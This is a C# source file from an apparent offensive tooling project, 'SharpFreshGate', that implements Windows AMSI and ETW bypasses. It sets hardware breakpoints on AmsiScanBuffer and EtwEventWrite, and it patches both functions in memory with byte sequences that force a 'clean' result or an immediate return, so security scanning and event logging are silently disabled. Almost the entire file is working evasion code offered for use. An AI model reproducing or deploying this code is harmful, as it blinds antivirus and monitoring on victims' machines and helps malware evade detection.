/**
 * HardwareBreakpoints.cs - Hardware breakpoint implementation for AMSI and ETW bypass
 * 
 * Uses DR0-DR3 debug registers to set hardware breakpoints on AMSI/ETW functions.
 * When the breakpoint hits, the exception handler patches the return value to
 * indicate success without actually executing the function.
 */

using System;
using System.Runtime.InteropServices;

namespace SharpFreshGate.Core
{
    public class HardwareBreakpoints
    {
        // Thread access rights
        private const uint THREAD_GET_CONTEXT = 0x0008;
        private const uint THREAD_SET_CONTEXT = 0x0010;
        private const uint THREAD_SUSPEND_RESUME = 0x0002;
        private const uint THREAD_ALL_ACCESS = 0x001F03FF;

        // DR7 control bits
        private const ulong DR7_L0 = 1 << 0;   // Local enable for DR0
        private const ulong DR7_L1 = 1 << 2;   // Local enable for DR1
        private const ulong DR7_L2 = 1 << 4;   // Local enable for DR2
        private const ulong DR7_L3 = 1 << 6;   // Local enable for DR3

        // Breakpoint type (execution breakpoint = 00)
        private const ulong DR7_BREAK_ON_EXEC = 0x00;
        
        // Length (1 byte = 00)
        private const ulong DR7_LEN_1 = 0x00;

        /// <summary>
        /// Sets a hardware breakpoint on the specified address using the given debug register (0-3)
        /// </summary>
        public static bool SetHardwareBreakpoint(IntPtr targetAddress, int drIndex)
        {
            if (drIndex < 0 || drIndex > 3)
            {
                Logger.Error("Invalid debug register index. Must be 0-3.");
                return false;
            }

            try
            {
                // Get current thread
                uint currentThreadId = DynamicInvoke.GetCurrentThreadId();
                IntPtr hThread = DynamicInvoke.OpenThread(
                    THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME,
                    false,
                    currentThreadId);

                if (hThread == IntPtr.Zero)
                {
                    // Fallback: use pseudo handle for current thread
                    hThread = DynamicInvoke.GetCurrentThread();
                }

                // Allocate aligned context structure
                CONTEXT64 ctx = new CONTEXT64();
                ctx.ContextFlags = NativeConstants.CONTEXT_DEBUG_REGISTERS;

                // Initialize arrays to avoid null reference
                ctx.FltSave.FloatRegisters = new M128A[8];
                ctx.FltSave.XmmRegisters = new M128A[16];
                ctx.FltSave.Reserved4 = new byte[96];
                ctx.VectorRegister = new M128A[26];

                // Get thread context
                bool result = DynamicInvoke.GetThreadContext(hThread, ref ctx);
                if (!result)
                {
                    Logger.Error($"GetThreadContext failed. Error: {Marshal.GetLastWin32Error()}");
                    return false;
                }

                // Set the debug register with target address
                switch (drIndex)
                {
                    case 0:
                        ctx.Dr0 = (ulong)targetAddress.ToInt64();
                        ctx.Dr7 |= DR7_L0;
                        // Set condition (00 = execute) and length (00 = 1 byte) for DR0
                        // Bits 16-17 = condition, bits 18-19 = length
                        ctx.Dr7 &= ~(0xFUL << 16); // Clear bits 16-19
                        break;
                    case 1:
                        ctx.Dr1 = (ulong)targetAddress.ToInt64();
                        ctx.Dr7 |= DR7_L1;
                        ctx.Dr7 &= ~(0xFUL << 20);
                        break;
                    case 2:
                        ctx.Dr2 = (ulong)targetAddress.ToInt64();
                        ctx.Dr7 |= DR7_L2;
                        ctx.Dr7 &= ~(0xFUL << 24);
                        break;
                    case 3:
                        ctx.Dr3 = (ulong)targetAddress.ToInt64();
                        ctx.Dr7 |= DR7_L3;
                        ctx.Dr7 &= ~(0xFUL << 28);
                        break;
                }

                // Clear DR6 (debug status register)
                ctx.Dr6 = 0;

                // Set thread context with new debug registers
                ctx.ContextFlags = NativeConstants.CONTEXT_DEBUG_REGISTERS;
                result = DynamicInvoke.SetThreadContext(hThread, ref ctx);
                
                if (!result)
                {
                    Logger.Error($"SetThreadContext failed. Error: {Marshal.GetLastWin32Error()}");
                    return false;
                }

                Logger.Success($"Hardware breakpoint set on DR{drIndex} at 0x{targetAddress.ToString("X")}");
                return true;
            }
            catch (Exception ex)
            {
                Logger.Error($"Exception setting hardware breakpoint: {ex.Message}");
                return false;
            }
        }

        /// <summary>
        /// Clears all hardware breakpoints
        /// </summary>
        public static bool ClearAllBreakpoints()
        {
            try
            {
                IntPtr hThread = DynamicInvoke.GetCurrentThread();

                CONTEXT64 ctx = new CONTEXT64();
                ctx.ContextFlags = NativeConstants.CONTEXT_DEBUG_REGISTERS;
                ctx.FltSave.FloatRegisters = new M128A[8];
                ctx.FltSave.XmmRegisters = new M128A[16];
                ctx.FltSave.Reserved4 = new byte[96];
                ctx.VectorRegister = new M128A[26];

                if (!DynamicInvoke.GetThreadContext(hThread, ref ctx))
                    return false;

                // Clear all debug registers
                ctx.Dr0 = 0;
                ctx.Dr1 = 0;
                ctx.Dr2 = 0;
                ctx.Dr3 = 0;
                ctx.Dr6 = 0;
                ctx.Dr7 = 0;

                return DynamicInvoke.SetThreadContext(hThread, ref ctx);
            }
            catch
            {
                return false;
            }
        }
    }

    /// <summary>
    /// AMSI and ETW bypass using hardware breakpoints
    /// </summary>
    public class AmsiEtwBypass
    {
        private static bool _initialized = false;
        private static IntPtr _amsiScanBufferAddr = IntPtr.Zero;
        private static IntPtr _etwEventWriteAddr = IntPtr.Zero;

        /// <summary>
        /// Initializes AMSI and ETW bypass using hardware breakpoints
        /// 
        /// Note: This sets breakpoints but requires a Vectored Exception Handler (VEH)
        /// to actually handle the breakpoint and modify the return value.
        /// For a simpler approach, we also provide the patch-based bypass.
        /// </summary>
        public static bool InitializeBreakpoints()
        {
            if (_initialized)
                return true;

            Logger.Info("Initializing AMSI/ETW bypass via hardware breakpoints...");

            // Get AmsiScanBuffer address
            _amsiScanBufferAddr = DynamicInvoke.GetFunctionAddress("amsi.dll", "AmsiScanBuffer");
            if (_amsiScanBufferAddr != IntPtr.Zero)
            {
                if (HardwareBreakpoints.SetHardwareBreakpoint(_amsiScanBufferAddr, 0))
                {
                    Logger.Success("AMSI breakpoint set successfully");
                }
            }
            else
            {
                Logger.Warning("AMSI DLL not loaded - skipping AMSI bypass");
            }

            // Get EtwEventWrite address
            _etwEventWriteAddr = DynamicInvoke.GetFunctionAddress("ntdll.dll", "EtwEventWrite");
            if (_etwEventWriteAddr != IntPtr.Zero)
            {
                if (HardwareBreakpoints.SetHardwareBreakpoint(_etwEventWriteAddr, 1))
                {
                    Logger.Success("ETW breakpoint set successfully");
                }
            }
            else
            {
                Logger.Warning("Could not find EtwEventWrite");
            }

            _initialized = true;
            return true;
        }

        /// <summary>
        /// Alternative: Patch-based AMSI bypass (patches AmsiScanBuffer to return AMSI_RESULT_CLEAN)
        /// This is more reliable than hardware breakpoints for most scenarios.
        /// </summary>
        public static bool PatchAmsi()
        {
            try
            {
                IntPtr amsiAddr = DynamicInvoke.GetFunctionAddress("amsi.dll", "AmsiScanBuffer");
                if (amsiAddr == IntPtr.Zero)
                {
                    Logger.Warning("AMSI not loaded - no patch needed");
                    return true; // Not an error if AMSI isn't loaded
                }

                // Patch: mov eax, 0x80070057 (E_INVALIDARG) ; ret
                // This makes AMSI return "invalid argument" which the host treats as clean
                byte[] patch = new byte[] { 
                    0xB8, 0x57, 0x00, 0x07, 0x80,  // mov eax, 0x80070057
                    0xC3                           // ret
                };

                // Change memory protection
                uint oldProtect;
                bool protectResult = DynamicInvoke.VirtualProtect(
                    amsiAddr, 
                    (UIntPtr)patch.Length, 
                    NativeConstants.PAGE_EXECUTE_READWRITE, 
                    out oldProtect);

                if (!protectResult)
                {
                    Logger.Error($"VirtualProtect failed: {Marshal.GetLastWin32Error()}");
                    return false;
                }

                // Write patch
                Marshal.Copy(patch, 0, amsiAddr, patch.Length);

                // Restore protection
                DynamicInvoke.VirtualProtect(amsiAddr, (UIntPtr)patch.Length, oldProtect, out _);

                Logger.Success("AMSI patched successfully");
                return true;
            }
            catch (Exception ex)
            {
                Logger.Error($"AMSI patch failed: {ex.Message}");
                return false;
            }
        }

        /// <summary>
        /// Patch-based ETW bypass (patches EtwEventWrite to return immediately)
        /// </summary>
        public static bool PatchEtw()
        {
            try
            {
                IntPtr etwAddr = DynamicInvoke.GetFunctionAddress("ntdll.dll", "EtwEventWrite");
                if (etwAddr == IntPtr.Zero)
                {
                    Logger.Error("Could not find EtwEventWrite");
                    return false;
                }

                // Patch: xor eax, eax ; ret (return 0 = success)
                byte[] patch = new byte[] {
                    0x48, 0x33, 0xC0,  // xor rax, rax
                    0xC3               // ret  
                };

                uint oldProtect;
                bool protectResult = DynamicInvoke.VirtualProtect(
                    etwAddr,
                    (UIntPtr)patch.Length,
                    NativeConstants.PAGE_EXECUTE_READWRITE,
                    out oldProtect);

                if (!protectResult)
                {
                    Logger.Error($"VirtualProtect failed: {Marshal.GetLastWin32Error()}");
                    return false;
                }

                Marshal.Copy(patch, 0, etwAddr, patch.Length);
                DynamicInvoke.VirtualProtect(etwAddr, (UIntPtr)patch.Length, oldProtect, out _);

                Logger.Success("ETW patched successfully");
                return true;
            }
            catch (Exception ex)
            {
                Logger.Error($"ETW patch failed: {ex.Message}");
                return false;
            }
        }

        /// <summary>
        /// Full bypass initialization - patches both AMSI and ETW
        /// </summary>
        public static bool Initialize()
        {
            Logger.Info("Initializing AMSI/ETW bypass...");
            
            bool amsiResult = PatchAmsi();
            bool etwResult = PatchEtw();
            
            return amsiResult && etwResult;
        }
    }
}
